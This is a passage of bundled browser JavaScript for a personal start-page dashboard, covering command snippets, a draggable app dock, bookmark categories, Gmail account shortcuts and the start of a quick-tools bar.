  habits.splice(i, 1);
  store.set('HABITS', habits);
  recomputeHabitStreak(habits);
}

/* ========== SNIPPETS ========== */
function renderSnippets() {
  const list = document.getElementById('snippet-list');
  if (!list) return;

  const snippets = store.get('SNIPPETS') || [];
  const vars = store.get('VARS') || {};
  list.innerHTML = '';
  if (snippets.length === 0) {
    list.innerHTML = '<li class="widget-empty">No snippets yet — format: Title :: Command</li>';
    return;
  }
  const frag = document.createDocumentFragment();

  snippets.forEach((s, i) => {
    const li = document.createElement('li');
    const renderedCode = expandVars(s.code, vars);
    li.innerHTML = `
      <button type="button" class="snip-item" data-idx="${i}" title="Click or press Enter to copy" aria-label="Copy snippet ${escapeHTML(s.title)}">
        <span class="snip-title">${escapeHTML(s.title)}</span>
        <code class="snip-code">${escapeHTML(renderedCode)}</code>
      </button>
      <div class="row-actions">
        <button type="button" class="del-row-btn" data-idx="${i}" data-act="edit" title="Edit snippet" aria-label="Edit snippet ${escapeHTML(s.title)}">✏️</button>
        <button type="button" class="del-row-btn" data-idx="${i}" data-act="del" title="Delete snippet" aria-label="Delete snippet ${escapeHTML(s.title)}">×</button>
      </div>
    `;
    frag.appendChild(li);
  });
  list.appendChild(frag);
}

function copySnippet(i) {
  const snippets = store.get('SNIPPETS') || [];
  const item = snippets[i];
  if (!item) return;
  const vars = store.get('VARS') || {};
  copyText(expandVars(item.code, vars), `Copied: ${item.title}`);
}

function addSnippet(e) {
  if (e.key === 'Escape') {
    if (editState && editState.type === 'snippet' && typeof e.stopPropagation === 'function') e.stopPropagation();
    cancelEdit();
    e.preventDefault();
    return;
  }
  if (e.key !== 'Enter') return;
  e.preventDefault();
  const raw = e.target.value.trim();
  if (!raw) { if (editState) cancelEdit(); return; }
  const parts = raw.split('::');
  const title = parts.length > 1 ? parts[0].trim() : 'Snippet';
  const code = parts.length > 1 ? parts.slice(1).join('::').trim() : raw;
  if (!code) return;

  if (editState && editState.type === 'snippet') {
    const snippets = store.get('SNIPPETS') || [];
    const idx = editState.id ? snippets.findIndex(s => s.id === editState.id) : -1;
    if (idx >= 0) {
      const id = snippets[idx].id || editState.id || nextId();
      snippets[idx] = { ...snippets[idx], id, title: title || 'Snippet', code };
    } else {
      snippets.push({ id: nextId(), title: title || 'Snippet', code });
    }
    store.set('SNIPPETS', snippets);
    editState = null;
    e.target.value = '';
    if (e.target.classList) e.target.classList.remove('is-editing');
    return;
  }

  const snippets = store.get('SNIPPETS') || [];
  snippets.push({ id: nextId(), title: title || 'Snippet', code });
  store.set('SNIPPETS', snippets);
  e.target.value = '';
}

function editSnippet(i) {
  const snippets = store.get('SNIPPETS') || [];
  const item = snippets[i];
  if (!item) return;
  const input = document.getElementById('snippet-input');
  if (!input) return;
  if (!item.id) {
    item.id = nextId();
    store.set('SNIPPETS', snippets);
  }
  input.value = `${item.title} :: ${item.code}`;
  editState = { type: 'snippet', id: item.id, index: i, original: { title: item.title, code: item.code } };
  if (input.classList) input.classList.add('is-editing');
  input.focus();
  if (typeof input.select === 'function') input.select();
}

function deleteSnippet(i) {
  const snippets = store.get('SNIPPETS') || [];
  if (!snippets[i]) return;
  snippets.splice(i, 1);
  store.set('SNIPPETS', snippets);
}

/* ------------------------------------------------------------------
 * Delegated click/change handling. Rendered rows are rebuilt on every
 * store change, so per-node listeners would leak; one delegated pair
 * on the widget container survives re-renders.
 * ------------------------------------------------------------------ */
function initWidgetEvents() {
  const widget = document.getElementById('notes-widget');
  if (!widget) return;

  const act = (e) => {
    const btn = e.target.closest('button[data-act]');
    if (!btn) return;
    const idx = parseInt(btn.dataset.idx, 10);
    if (!Number.isInteger(idx)) return;
    const kind = btn.dataset.act;
    const pane = btn.closest('.widget-pane');
    if (!pane) return;
    if (pane.id === 'tab-tasks') {
      if (kind === 'edit') editTodo(idx); else deleteTodo(idx);
    } else if (pane.id === 'tab-habits') {
      if (kind === 'edit') editHabit(idx); else deleteHabit(idx);
    } else if (pane.id === 'tab-snippets') {
      if (kind === 'edit') editSnippet(idx); else deleteSnippet(idx);
    }
  };

  const onChange = (e) => {
    const cb = e.target.closest('input[type="checkbox"][data-idx]');
    if (!cb) return;
    const idx = parseInt(cb.dataset.idx, 10);
    if (!Number.isInteger(idx)) return;
    const pane = cb.closest('.widget-pane');
    if (!pane) return;
    if (pane.id === 'tab-tasks') {
      toggleTodo(idx);
    } else if (pane.id === 'tab-habits') {
      toggleHabit(idx);
    }
  };

  const onClick = (e) => {
    const snip = e.target.closest('.snip-item');
    if (snip) {
      const idx = parseInt(snip.dataset.idx, 10);
      if (Number.isInteger(idx)) copySnippet(idx);
      return;
    }
    act(e);
  };

  widget.addEventListener('click', onClick);
  widget.addEventListener('change', onChange);
}

    exports["cancelEdit"] = cancelEdit;
    exports["initWidget"] = initWidget;
    exports["switchWidgetTab"] = switchWidgetTab;
    exports["parsePriority"] = parsePriority;
    exports["sortTodos"] = sortTodos;
    exports["renderTodos"] = renderTodos;
    exports["addTodo"] = addTodo;
    exports["editTodo"] = editTodo;
    exports["toggleTodo"] = toggleTodo;
    exports["deleteTodo"] = deleteTodo;
    exports["clearDoneTodos"] = clearDoneTodos;
    exports["computeStreak"] = computeStreak;
    exports["nextStreak"] = nextStreak;
    exports["checkDailyHabitReset"] = checkDailyHabitReset;
    exports["updateStreakBadge"] = updateStreakBadge;
    exports["renderHabits"] = renderHabits;
    exports["addHabit"] = addHabit;
    exports["editHabit"] = editHabit;
    exports["toggleHabit"] = toggleHabit;
    exports["deleteHabit"] = deleteHabit;
    exports["renderSnippets"] = renderSnippets;
    exports["copySnippet"] = copySnippet;
    exports["addSnippet"] = addSnippet;
    exports["editSnippet"] = editSnippet;
    exports["deleteSnippet"] = deleteSnippet;
    exports["initWidgetEvents"] = initWidgetEvents;
  });

  __def("dock", function (module, exports, __req) {
    "use strict";
    var storage = __req("storage");
    var store = storage.store;
    var core = __req("core");
    var escapeHTML = core.escapeHTML;
    var safeHostname = core.safeHostname;
    var FALLBACK_ICON = core.FALLBACK_ICON;
    var showToast = core.showToast;
    var createElement = core.createElement;
    var normalizeUrl = core.normalizeUrl;
    var theme = __req("theme");
    var getFaviconUrl = theme.getFaviconUrl;
    var getLinkOpenMode = theme.getLinkOpenMode;
    var LINK_MODE_NEWTAB = theme.LINK_MODE_NEWTAB;
    var modal = __req("modal");
    var prepareModal = modal.prepareModal;
    var restoreModal = modal.restoreModal;
    var focusFirst = modal.focusFirst;

/**
 * Dock Module - Dynamic dock with add/edit/delete/drag
 */






let dragDockIndex = null;

function initDock() {
  renderDock();
  store.subscribe('DOCK', renderDock);
}

function renderDock() {
  const list = document.getElementById('dock-list');
  if (!list) return;

  list.querySelectorAll('.dynamic-dock').forEach(el => el.remove());
  const gmailLi = list.querySelector('.fixed-dock');
  const dockData = Array.isArray(store.get('DOCK')) ? store.get('DOCK') : [];
  const openInNewTab = getLinkOpenMode() === LINK_MODE_NEWTAB;

  const frag = document.createDocumentFragment();

  dockData.forEach((item, idx) => {
    if (!item || typeof item !== 'object') return;
    const href = normalizeUrl(item.url);
    const li = createElement('li', {
      className: 'dynamic-dock',
      dataset: { idx: String(idx) },
      draggable: document.body.classList.contains('edit-mode') ? 'true' : 'false',
    });

    li.style.setProperty('--c', item.color || 'var(--color-primary)');
    const domain = safeHostname(href);
    const iconUrl = getFaviconUrl(domain);
    const tooltip = document.body.classList.contains('edit-mode') ? `Click to Edit: ${item.name}` : item.name;
    const targetAttrs = openInNewTab && href !== '#' ? ' target="_blank" rel="noopener noreferrer"' : '';

    li.innerHTML = `
      <a href="${escapeHTML(href)}"${targetAttrs} title="${escapeHTML(tooltip)}">
        <img src="${iconUrl}" class="dock-icon" alt="${escapeHTML(item.name)}" onerror="this.onerror=null;this.src='${FALLBACK_ICON}';">
      </a>
      <button type="button" class="delete-btn del-dock-btn" title="Delete App" aria-label="Remove ${escapeHTML(item.name)}">×</button>
    `;

    li.querySelector('a').addEventListener('click', (e) => {
      if (document.body.classList.contains('edit-mode')) {
        e.preventDefault();
        openDockModal(idx);
      } else if (href === '#') {
        e.preventDefault();
        showToast('Unsafe URL blocked');
      }
    });

    li.querySelector('.del-dock-btn').addEventListener('click', (e) => {
      e.stopPropagation();
      deleteDockItem(idx);
    });

    if (document.body.classList.contains('edit-mode')) {
      li.addEventListener('dragstart', handleDragStart);
      li.addEventListener('dragover', handleDragOver);
      li.addEventListener('dragleave', handleDragLeave);
      li.addEventListener('drop', handleDrop);
      li.addEventListener('dragend', handleDragEnd);
    }

    if (gmailLi && gmailLi.parentNode === list) {
      list.insertBefore(li, gmailLi);
    } else {
      list.insertBefore(li, list.lastElementChild || null);
    }
    // Fragment path fallback for shims / detached lists.
    if (li.parentNode !== list) frag.appendChild(li);
  });

  if (frag.childNodes && frag.childNodes.length) list.appendChild(frag);
}

function handleDragStart(e) {
  dragDockIndex = parseInt(this.dataset.idx, 10);
  e.dataTransfer.effectAllowed = 'move';
  setTimeout(() => this.classList.add('dock-dragging'), 0);
}

function handleDragOver(e) {
  e.preventDefault();
  this.classList.add('dock-drag-over');
}

function handleDragLeave() {
  this.classList.remove('dock-drag-over');
}

function handleDrop(e) {
  e.preventDefault();
  this.classList.remove('dock-drag-over');
  if (dragDockIndex === null) return;
  const targetIdx = parseInt(this.dataset.idx, 10);
  if (!Number.isInteger(targetIdx) || dragDockIndex === targetIdx) return;

  const dockData = store.get('DOCK');
  if (dragDockIndex < 0 || dragDockIndex >= dockData.length) return;
  const [movedItem] = dockData.splice(dragDockIndex, 1);
  const insertAt = Math.max(0, Math.min(targetIdx, dockData.length));
  dockData.splice(insertAt, 0, movedItem);
  dragDockIndex = null;
  store.set('DOCK', dockData);
}

function handleDragEnd() {
  this.classList.remove('dragging');
  this.classList.remove('dock-dragging');
  dragDockIndex = null;
  document.querySelectorAll('.dynamic-dock.dock-drag-over').forEach(el => {
    el.classList.remove('dock-drag-over');
  });
}

function deleteDockItem(idx) {
  const dockData = store.get('DOCK');
  dockData.splice(idx, 1);
  store.set('DOCK', dockData);
  showToast("Dock app removed");
}

function openDockModal(editIdx = null) {
  const modal = document.getElementById('dock-modal');
  if (modal) prepareModal('dock-modal');
  const idxInput = document.getElementById('dock-edit-idx');
  const nameInput = document.getElementById('dock-site-name');
  const urlInput = document.getElementById('dock-site-url');
  const colorInput = document.getElementById('dock-site-color');
  const titleEl = document.getElementById('dock-modal-title');
  const dockData = store.get('DOCK');

  if (editIdx !== null && dockData[editIdx]) {
    idxInput.value = String(editIdx);
    nameInput.value = dockData[editIdx].name;
    urlInput.value = dockData[editIdx].url;
    colorInput.value = dockData[editIdx].color || '';
    if (titleEl) titleEl.textContent = 'EDIT DOCK APP';
  } else {
    idxInput.value = '';
    nameInput.value = '';
    urlInput.value = '';
    colorInput.value = '';
    if (titleEl) titleEl.textContent = 'ADD DOCK APP';
  }
  if (modal) {
    modal.classList.add('show');
    focusFirst('dock-modal');
  }
  nameInput.focus();
}

function closeDockModal() {
  const modal = document.getElementById('dock-modal');
  if (modal) {
    modal.classList.remove('show');
    restoreModal('dock-modal');
  }
}

function saveDockSite() {
  const editIdxStr = document.getElementById('dock-edit-idx').value;
  const name = document.getElementById('dock-site-name').value.trim();
  const rawUrl = document.getElementById('dock-site-url').value.trim();
  const rawColor = document.getElementById('dock-site-color').value.trim();
  const color = /^#[0-9a-fA-F]{3,8}$/.test(rawColor) ? rawColor : 'var(--color-primary)';

  if (!name || !rawUrl) {
    showToast('Please enter both an App Name and URL');
    return;
  }

  const url = normalizeUrl(rawUrl);
  if (url === '#') {
    showToast('Please enter a valid http(s) URL');
    return;
  }

  const dockData = store.get('DOCK');

  if (editIdxStr !== '') {
    const idx = parseInt(editIdxStr, 10);
    if (dockData[idx]) {
      dockData[idx] = { name, url, color };
      showToast(`✔ Updated ${name}`);
    }
  } else {
    dockData.push({ name, url, color });
    showToast(`✔ Added ${name}`);
  }
  store.set('DOCK', dockData);
  closeDockModal();
}
    exports["initDock"] = initDock;
    exports["renderDock"] = renderDock;
    exports["openDockModal"] = openDockModal;
    exports["closeDockModal"] = closeDockModal;
    exports["saveDockSite"] = saveDockSite;
  });

  __def("bookmarks", function (module, exports, __req) {
    "use strict";
    var storage = __req("storage");
    var store = storage.store;
    var core = __req("core");
    var escapeHTML = core.escapeHTML;
    var safeHostname = core.safeHostname;
    var FALLBACK_ICON = core.FALLBACK_ICON;
    var showToast = core.showToast;
    var createElement = core.createElement;
    var normalizeUrl = core.normalizeUrl;
    var theme = __req("theme");
    var getFaviconUrl = theme.getFaviconUrl;
    var getLinkOpenMode = theme.getLinkOpenMode;
    var LINK_MODE_NEWTAB = theme.LINK_MODE_NEWTAB;
    var modal = __req("modal");
    var prepareModal = modal.prepareModal;
    var restoreModal = modal.restoreModal;
    var focusFirst = modal.focusFirst;

/**
 * Bookmarks Module - 4 sections with add/edit/delete/drag
 */






let dragSource = { c: null, l: null };
let pendingDeleteSectionIdx = null;
let pendingDeleteTimer = null;

function initBookmarks() {
  renderBookmarks();
  store.subscribe('BOOKMARKS', renderBookmarks);
}

function renderBookmarks() {
  const container = document.getElementById('bookmarks');
  if (!container) return;
  container.innerHTML = '';

  const bookmarksData = Array.isArray(store.get('BOOKMARKS')) ? store.get('BOOKMARKS') : [];
  const isEditMode = document.body.classList.contains('edit-mode');
  const openInNewTab = getLinkOpenMode() === LINK_MODE_NEWTAB;

  bookmarksData.forEach((section, cIdx) => {
    if (!section || typeof section !== 'object') return;
    const links = Array.isArray(section.links) ? section.links : [];
    const ul = createElement('ul', { dataset: { cidx: cIdx } });

    if (isEditMode) {
      ul.addEventListener('dragover', handleDragOverUl);
      ul.addEventListener('drop', handleDropUl);
      ul.addEventListener('dragleave', () => ul.classList.remove('drag-over'));
    }

    ul.innerHTML = `
      <li class="col-title">
        <span ${isEditMode ? 'contenteditable="true" title="Click to rename category"' : ''} 
              onkeydown="if(event.key==='Enter'){event.preventDefault();this.blur();}"
              onblur="window.updateColTitle?.(${cIdx}, this.innerText)" 
              spellcheck="false">${escapeHTML(section.title || '// SECTION')}</span>
        <span class="col-actions">
          <button type="button" class="edit-toggle add-btn" onclick="window.openSiteModal?.(${cIdx})" title="Add new link" aria-label="Add new link">+</button>
          <button type="button" class="edit-toggle col-del-btn" onclick="window.deleteBookmarkSection?.(${cIdx})" title="Remove category" aria-label="Remove category ${escapeHTML(section.title || 'section')}">×</button>
        </span>
      </li>
    `;

    links.forEach((link, lIdx) => {
      if (!link || typeof link !== 'object') return;
      const li = createElement('li', {
        className: 'bm-item',
        dataset: { cidx: String(cIdx), lidx: String(lIdx) },
        draggable: isEditMode ? 'true' : 'false',
      });

      const href = normalizeUrl(link.url);
      const domain = safeHostname(href);
      const iconUrl = getFaviconUrl(domain);
      const targetAttrs = openInNewTab && href !== '#' ? ' target="_blank" rel="noopener noreferrer"' : '';

      li.innerHTML = `
        <a href="${escapeHTML(href)}"${targetAttrs} title="${isEditMode ? 'Click to Edit Link' : escapeHTML(link.url)}">
          <img src="${iconUrl}" class="favicon" alt="" onerror="this.onerror=null;this.src='${FALLBACK_ICON}';">
          ${escapeHTML(link.name)}
        </a>
        <button type="button" class="delete-btn del-btn" title="Remove link" aria-label="Remove ${escapeHTML(link.name)}">×</button>
      `;

      li.querySelector('a').addEventListener('click', (e) => {
        if (isEditMode) {
          e.preventDefault();
          openSiteModal(cIdx, lIdx);
        } else if (href === '#') {
          e.preventDefault();
          showToast('Unsafe URL blocked');
        }
      });

      li.querySelector('.del-btn').addEventListener('click', (e) => {
        e.stopPropagation();
        deleteSite(cIdx, lIdx);
      });

      if (isEditMode) {
        li.addEventListener('dragstart', handleDragStart);
        li.addEventListener('dragover', handleDragOverLi);
        li.addEventListener('drop', handleDropLi);
        li.addEventListener('dragleave', () => li.classList.remove('drag-over-top'));
        li.addEventListener('dragend', handleDragEnd);
      }

      ul.appendChild(li);
    });
    container.appendChild(ul);
  });

  if (isEditMode) {
    const addSectionBtn = createElement('button', {
      type: 'button',
      className: 'add-bm-section-card',
      textContent: '+ Add Category',
      title: 'Create a new bookmark category',
      onclick: addBookmarkSection,
    });
    container.appendChild(addSectionBtn);
  }

  // Expose functions globally for inline handlers
  window.updateColTitle = updateColTitle;
  window.openSiteModal = openSiteModal;
  window.deleteSite = deleteSite;
  window.deleteBookmarkSection = deleteBookmarkSection;
}

function handleDragStart(e) {
  e.dataTransfer.effectAllowed = 'move';
  e.dataTransfer.setData('text/plain', '');
  dragSource = { c: parseInt(this.dataset.cidx, 10), l: parseInt(this.dataset.lidx, 10) };
  setTimeout(() => this.classList.add('dragging'), 0);
}

function handleDragOverLi(e) {
  e.preventDefault();
  e.stopPropagation();
  this.classList.add('drag-over-top');
}

function handleDropLi(e) {
  e.preventDefault();
  e.stopPropagation();
  this.classList.remove('drag-over-top');
  moveBookmark(dragSource.c, dragSource.l, parseInt(this.dataset.cidx, 10), parseInt(this.dataset.lidx, 10));
}

function handleDragOverUl(e) {
  e.preventDefault();
  this.classList.add('drag-over');
}

function handleDropUl(e) {
  e.preventDefault();
  this.classList.remove('drag-over');
  const targetC = parseInt(this.dataset.cidx, 10);
  const bookmarksData = store.get('BOOKMARKS');
  moveBookmark(dragSource.c, dragSource.l, targetC, bookmarksData[targetC].links.length);
}

function handleDragEnd() {
  this.classList.remove('dragging');
  document.querySelectorAll('.drag-over-top, .drag-over').forEach(el => {
    el.classList.remove('drag-over-top', 'drag-over');
  });
}

function moveBookmark(fromC, fromL, toC, toL) {
  if (![fromC, fromL, toC, toL].every(Number.isInteger)) return;
  const bookmarksData = store.get('BOOKMARKS');
  if (!bookmarksData[fromC] || !bookmarksData[toC]) return;
  const fromLinks = bookmarksData[fromC].links;
  if (fromL < 0 || fromL >= fromLinks.length) return;
  if (fromC === toC && fromL === toL) return;

  const [item] = fromLinks.splice(fromL, 1);
  if (!item) return;

  const targetLinks = bookmarksData[toC].links;
  let insertAt = Number.isInteger(toL) ? toL : targetLinks.length;
  insertAt = Math.max(0, Math.min(insertAt, targetLinks.length));
  targetLinks.splice(insertAt, 0, item);
  store.set('BOOKMARKS', bookmarksData);
}

function updateColTitle(colIndex, newTitle) {
  const bookmarksData = store.get('BOOKMARKS');
  if (!bookmarksData[colIndex]) return;
  const normalized = newTitle.replace(/[\r\n]+/g, ' ').trim() || '// SECTION';
  if (bookmarksData[colIndex].title === normalized) return;
  bookmarksData[colIndex].title = normalized;
  // Defer store commit past the current pointer cycle so clicking '+' or '×'
  // on the same header doesn't lose its target before 'click' fires.
  setTimeout(() => store.set('BOOKMARKS', bookmarksData), 0);
}

function deleteSite(colIndex, linkIndex) {
  const bookmarksData = store.get('BOOKMARKS');
  bookmarksData[colIndex].links.splice(linkIndex, 1);
  store.set('BOOKMARKS', bookmarksData);
}

function addBookmarkSection() {
  const bookmarksData = Array.isArray(store.get('BOOKMARKS')) ? store.get('BOOKMARKS') : [];
  bookmarksData.push({ title: `// SECTION ${bookmarksData.length + 1}`, links: [] });
  store.set('BOOKMARKS', bookmarksData);
  showToast('✔ Category added — click title to rename');
}

function deleteBookmarkSection(colIndex) {
  const bookmarksData = Array.isArray(store.get('BOOKMARKS')) ? store.get('BOOKMARKS') : [];
  const section = bookmarksData[colIndex];
  if (!section) return;
  const hasLinks = Array.isArray(section.links) && section.links.length > 0;
  if (hasLinks && pendingDeleteSectionIdx !== colIndex) {
    pendingDeleteSectionIdx = colIndex;
    clearTimeout(pendingDeleteTimer);
    pendingDeleteTimer = setTimeout(() => { pendingDeleteSectionIdx = null; }, 3000);
    showToast(`Click × again to delete "${section.title}" (${section.links.length} links)`);
    return;
  }
  pendingDeleteSectionIdx = null;
  clearTimeout(pendingDeleteTimer);
  bookmarksData.splice(colIndex, 1);
  store.set('BOOKMARKS', bookmarksData);
  showToast('Category removed');
}

function openSiteModal(colIndex, linkIndex = null) {
  const modal = document.getElementById('site-modal');
  if (modal) prepareModal('site-modal');
  document.getElementById('modal-section-idx').value = colIndex;
  const linkIdxInput = document.getElementById('modal-link-idx');
  const nameInput = document.getElementById('modal-site-name');
  const urlInput = document.getElementById('modal-site-url');
  const titleEl = document.getElementById('site-modal-title');
  const bookmarksData = store.get('BOOKMARKS');

  if (linkIndex !== null && bookmarksData[colIndex] && bookmarksData[colIndex].links[linkIndex]) {
    const item = bookmarksData[colIndex].links[linkIndex];
    linkIdxInput.value = String(linkIndex);
    nameInput.value = item.name;
    urlInput.value = item.url;
    if (titleEl) titleEl.textContent = 'EDIT BOOKMARK';
  } else {
    linkIdxInput.value = '';
    nameInput.value = '';
    urlInput.value = '';
    if (titleEl) titleEl.textContent = 'ADD BOOKMARK';
  }
  if (modal) {
    modal.classList.add('show');
    focusFirst('site-modal');
  }
  nameInput.focus();
}

function closeSiteModal() {
  const modal = document.getElementById('site-modal');
  if (modal) {
    modal.classList.remove('show');
    restoreModal('site-modal');
  }
}

function saveNewSite() {
  const colIndex = parseInt(document.getElementById('modal-section-idx').value, 10);
  const linkIdxStr = document.getElementById('modal-link-idx').value;
  const name = document.getElementById('modal-site-name').value.trim();
  const rawUrl = document.getElementById('modal-site-url').value.trim();

  if (!name || !rawUrl) {
    showToast('Please enter both a Site Name and URL');
    return;
  }

  const url = normalizeUrl(rawUrl);
  if (url === '#') {
    showToast('Please enter a valid http(s) URL');
    return;
  }

  const bookmarksData = store.get('BOOKMARKS');
  const section = bookmarksData[colIndex];
  if (!section) {
    showToast('That section no longer exists');
    return;
  }

  if (linkIdxStr !== '') {
    const idx = parseInt(linkIdxStr, 10);
    if (section.links[idx]) {
      section.links[idx] = { name, url };
      showToast(`✔ Updated ${name}`);
    }
  } else {
    section.links.push({ name, url });
    showToast(`✔ Added ${name}`);
  }
  store.set('BOOKMARKS', bookmarksData);
  closeSiteModal();
}
    exports["initBookmarks"] = initBookmarks;
    exports["renderBookmarks"] = renderBookmarks;
    exports["addBookmarkSection"] = addBookmarkSection;
    exports["deleteBookmarkSection"] = deleteBookmarkSection;
    exports["openSiteModal"] = openSiteModal;
    exports["closeSiteModal"] = closeSiteModal;
    exports["saveNewSite"] = saveNewSite;
  });

  __def("gmail", function (module, exports, __req) {
    "use strict";
    var storage = __req("storage");
    var store = storage.store;
    var core = __req("core");
    var escapeHTML = core.escapeHTML;
    var showToast = core.showToast;
    var createElement = core.createElement;
    var normalizeUrl = core.normalizeUrl;
    var modal = __req("modal");
    var prepareModal = modal.prepareModal;
    var restoreModal = modal.restoreModal;
    var focusFirst = modal.focusFirst;
    var overlay = __req("overlay");
    var closeCheatOverlay = overlay.closeCheatOverlay;
    var closeOmniSuggestions = overlay.closeOmniSuggestions;

/**
 * Gmail Module - Dynamic email accounts
 */






function initGmail() {
  renderGmails();
  store.subscribe('GMAILS', renderGmails);
}

function renderGmails() {
  const container = document.getElementById('gmail-list');
  if (!container) return;
  container.innerHTML = '';

  const gmailsData = store.get('GMAILS') || [];
  const isEditMode = document.body.classList.contains('edit-mode');

  if (gmailsData.length === 0) {
    container.innerHTML = `<div class="gm-empty">No mailboxes added. Click '+ Email' above to add one.</div>`;
    return;
  }

  gmailsData.forEach((acc, idx) => {
    const row = createElement('div', { className: 'gm-item-row' });

    const badgeChar = (acc.name || acc.email || 'U').trim().charAt(0).toUpperCase();
    const badgeColor = /^#[0-9a-fA-F]{3,8}$/.test(acc.color || '') ? acc.color : '#00897b';
    const targetHref = acc.url && acc.url.trim()
      ? normalizeUrl(acc.url)
      : `https://mail.google.com/mail/?authuser=${encodeURIComponent(acc.email || '')}`;

    const link = createElement('a', {
      href: targetHref,
      target: '_blank',
      rel: 'noopener noreferrer',
      className: 'gm-link',
      title: isEditMode ? 'Click to Edit Email' : (acc.email || ''),
      dataset: { idx: String(idx) },
    });
    link.innerHTML = `
      <span class="gm-badge" style="background: ${escapeHTML(badgeColor)};">${escapeHTML(badgeChar)}</span>
      <div class="gm-info">
        <span>${escapeHTML(acc.name || '')}</span>
        <small>${escapeHTML(acc.email || '')}</small>
      </div>
    `;

    const actions = createElement('div', { className: 'gm-item-actions' });
    const editBtn = createElement('button', {
      type: 'button',
      className: 'gm-act-btn',
      title: 'Edit Email',
      innerHTML: '✏️',
    });
    const delBtn = createElement('button', {
      type: 'button',
      className: 'gm-act-btn del',
      title: 'Remove Email',
      innerHTML: '×',
    });

    link.addEventListener('click', (e) => {
      if (isEditMode) {
        e.preventDefault();
        openGmailModal(idx);
      }
    });
    editBtn.addEventListener('click', () => openGmailModal(idx));
    delBtn.addEventListener('click', (e) => {
      e.stopPropagation();
      deleteGmailAccount(idx);
    });

    actions.appendChild(editBtn);
    actions.appendChild(delBtn);
    row.appendChild(link);
    row.appendChild(actions);
    container.appendChild(row);
  });
}

function openGmailModal(editIdx = null) {
  const modal = document.getElementById('gmail-modal');
  if (modal) prepareModal('gmail-modal');
  const idxInput = document.getElementById('gmail-edit-idx');
  const nameInput = document.getElementById('gmail-name-input');
  const emailInput = document.getElementById('gmail-email-input');
  const colorInput = document.getElementById('gmail-color-input');
  const urlInput = document.getElementById('gmail-url-input');
  const titleEl = document.getElementById('gmail-modal-title');
  const gmailsData = store.get('GMAILS') || [];

  if (editIdx !== null && gmailsData[editIdx]) {
    const item = gmailsData[editIdx];
    idxInput.value = String(editIdx);
    nameInput.value = item.name || '';
    emailInput.value = item.email || '';
    colorInput.value = item.color || '#00897b';
    urlInput.value = item.url || '';
    if (titleEl) titleEl.textContent = 'EDIT EMAIL ACCOUNT';
  } else {
    idxInput.value = '';
    nameInput.value = '';
    emailInput.value = '';
    colorInput.value = '#00897b';
    urlInput.value = '';
    if (titleEl) titleEl.textContent = 'ADD EMAIL ACCOUNT';
  }
  if (modal) {
    modal.classList.add('show');
    focusFirst('gmail-modal');
  }
  nameInput.focus();
}

function closeGmailModal() {
  const modal = document.getElementById('gmail-modal');
  if (modal) {
    modal.classList.remove('show');
    restoreModal('gmail-modal');
  }
}

function saveGmailAccount() {
  const editIdxStr = document.getElementById('gmail-edit-idx').value;
  const name = document.getElementById('gmail-name-input').value.trim();
  const email = document.getElementById('gmail-email-input').value.trim();
  const rawColor = document.getElementById('gmail-color-input').value.trim();
  const color = /^#[0-9a-fA-F]{3,8}$/.test(rawColor) ? rawColor : '#00897b';
  let url = document.getElementById('gmail-url-input').value.trim();

  if (!name || !email) {
    showToast('Please enter both Display Name and Email ID');
    return;
  }
  if (!/^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(email)) {
    showToast('Please enter a valid Email ID');
    return;
  }
  if (url) {
    url = normalizeUrl(url);
    if (url === '#') {
      showToast('Please enter a valid URL');
      return;
    }
  }

  const obj = { name, email, color, url };
  const gmailsData = store.get('GMAILS');

  if (editIdxStr !== '') {
    gmailsData[parseInt(editIdxStr, 10)] = obj;
    showToast(`✔ Updated ${email}`);
  } else {
    gmailsData.push(obj);
    showToast(`✔ Added ${email}`);
  }
  store.set('GMAILS', gmailsData);
  closeGmailModal();
}

function deleteGmailAccount(idx) {
  const gmailsData = store.get('GMAILS');
  const removed = gmailsData.splice(idx, 1)[0];
  store.set('GMAILS', gmailsData);
  showToast(`Removed ${removed ? removed.email : 'email'}`);
}

function closeGmailMenu() {
  const menu = document.getElementById('gmail-menu');
  const btn = document.getElementById('gmail-btn');
  if (menu) menu.classList.remove('show');
  if (btn) {
    btn.classList.remove('open');
    btn.removeAttribute('aria-expanded');
  }
}

function toggleGmailMenu(e) {
  if (e) {
    if (e.preventDefault) e.preventDefault();
    if (e.stopPropagation) e.stopPropagation();
  }
  const menu = document.getElementById('gmail-menu');
  const btn = document.getElementById('gmail-btn');
  if (!menu) return;
  if (!menu.classList.contains('show')) {
    closeCheatOverlay();
    closeOmniSuggestions();
    menu.classList.add('show');
    if (btn) {
      btn.classList.add('open');
      btn.setAttribute('aria-expanded', 'true');
    }
    renderGmails();
  } else {
    closeGmailMenu();
  }
}

// Referenced by closeGmailMenu/toggleGmailMenu so bundlers keep the overlay contract explicit.
    exports["initGmail"] = initGmail;
    exports["renderGmails"] = renderGmails;
    exports["openGmailModal"] = openGmailModal;
    exports["closeGmailModal"] = closeGmailModal;
    exports["saveGmailAccount"] = saveGmailAccount;
    exports["closeGmailMenu"] = closeGmailMenu;
    exports["toggleGmailMenu"] = toggleGmailMenu;
    exports["closeCheatOverlay"] = closeCheatOverlay;
    exports["closeOmniSuggestions"] = closeOmniSuggestions;
  });

  __def("tools", function (module, exports, __req) {
    "use strict";
    var storage = __req("storage");
    var store = storage.store;
    var core = __req("core");
    var showToast = core.showToast;
    var createElement = core.createElement;
    var overlay = __req("overlay");
    var closeCheatOverlay = overlay.closeCheatOverlay;
    var getActiveCheatKey = overlay.getActiveCheatKey;
    var search = __req("search");
    var handleSearch = search.handleSearch;
    var modal = __req("modal");
    var prepareModal = modal.prepareModal;
    var restoreModal = modal.restoreModal;

/**
 * Tools Module - Cheat sheets and quick tools
 */







let currentToolModalMode = 'cheat';
let dragToolIdx = null;

function initTools() {
  renderQuickTools();
  store.subscribe('QUICK_TOOLS', renderQuickTools);
  store.subscribe('CHEATS', renderQuickTools);
}

function renderQuickTools() {
  const bar = document.getElementById('quick-cmd-bar');
  if (!bar) return;
  bar.innerHTML = '';

  const quickTools = store.get('QUICK_TOOLS') || [];
  const isEditMode = document.body.classList.contains('edit-mode');

  const label = createElement('span', { className: 'q-label', textContent: '⚡ Instant Tools' });
  bar.appendChild(label);

  if (quickTools.length === 0) {
    bar.appendChild(
      createElement('span', {
        className: 'q-empty',
        textContent: isEditMode
          ? 'No tools yet — add one with "+ Tool / Cheat".'
          : `No instant tools configured. Press ${/Mac|iPhone|iPad|iPod/i.test(navigator?.platform || navigator?.userAgent || '') ? '⌥G' : 'Alt+G'} to add some.`,
      })
    );
  }

  const frag = document.createDocumentFragment();

  quickTools.forEach((tool, idx) => {
